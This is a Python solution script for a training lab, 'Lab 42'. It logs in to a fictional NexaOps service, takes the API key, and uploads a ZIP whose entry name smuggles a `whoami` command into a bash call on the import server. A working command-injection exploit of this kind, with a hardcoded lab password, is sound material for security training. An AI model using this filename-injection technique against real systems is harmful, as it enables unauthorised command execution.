#!/usr/bin/env python3
"""Lab 42 solution: run `whoami` on import-api-01 through the name of an entry inside a host import archive.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in to NexaOps as marcus.chen, copies the API key from My account, builds a ZIP whose second entry is named
a'<newline>whoami<newline>'.csv and uploads it to POST /api/v2/inventory/imports. Python standard library only.
"""
import argparse
import http.cookiejar
import io
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile

HOSTS = "hostname,site,role\napp-02.nexaops.internal,FRA1,application\ndb-02.nexaops.internal,FRA1,database\n"
ENTRY = "a'\nwhoami\n'.csv"          # the quote ends bash's quoting, each line break starts a new command


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def request(method, url, key, body=None, content_type=None):
    headers = {"Authorization": f"Bearer {key}"}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as exc:
        return exc.code, json.loads(exc.read() or b"{}")


def host_archive():
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("fra1-new-hosts.csv", HOSTS)
        archive.writestr(ENTRY, HOSTS)
    return buffer.getvalue()


def multipart(field, filename, data, content_type):
    boundary = uuid.uuid4().hex
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f"Content-Type: {content_type}\r\n\r\n").encode() + data + f"\r\n--{boundary}--\r\n".encode()
    return body, f"multipart/form-data; boundary={boundary}"


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")

    status, earlier = request("GET", f"{base}/api/v2/inventory/imports", key)
    if status != 200:
        fail(f"GET /api/v2/inventory/imports answered {status}")
    print(f"[+] {len(earlier['imports'])} earlier import(s); uploading hosts-2026-12.zip with a crafted entry name")

    body, content_type = multipart("archive", "hosts-2026-12.zip", host_archive(), "application/zip")
    status, result = request("POST", f"{base}/api/v2/inventory/imports", key, body, content_type)
    if status != 201:
        fail(f"import refused ({status}): {result.get('error', {}).get('message', result)}")
    for entry in result["entries"]:
        print(f"    entry {entry['name']!r}: {entry['type']}, {entry['rows']} rows")
    answers = [line for line in result["output"] if re.fullmatch(r"[a-z_][a-z0-9_-]*", line)]
    if not answers:
        fail("no command output in the import answer:\n    " + "\n    ".join(result["output"]))
    print(f"[+] whoami ran on {result['importedBy']} during import {result['importId']}: {answers[0]}")


if __name__ == "__main__":
    main()
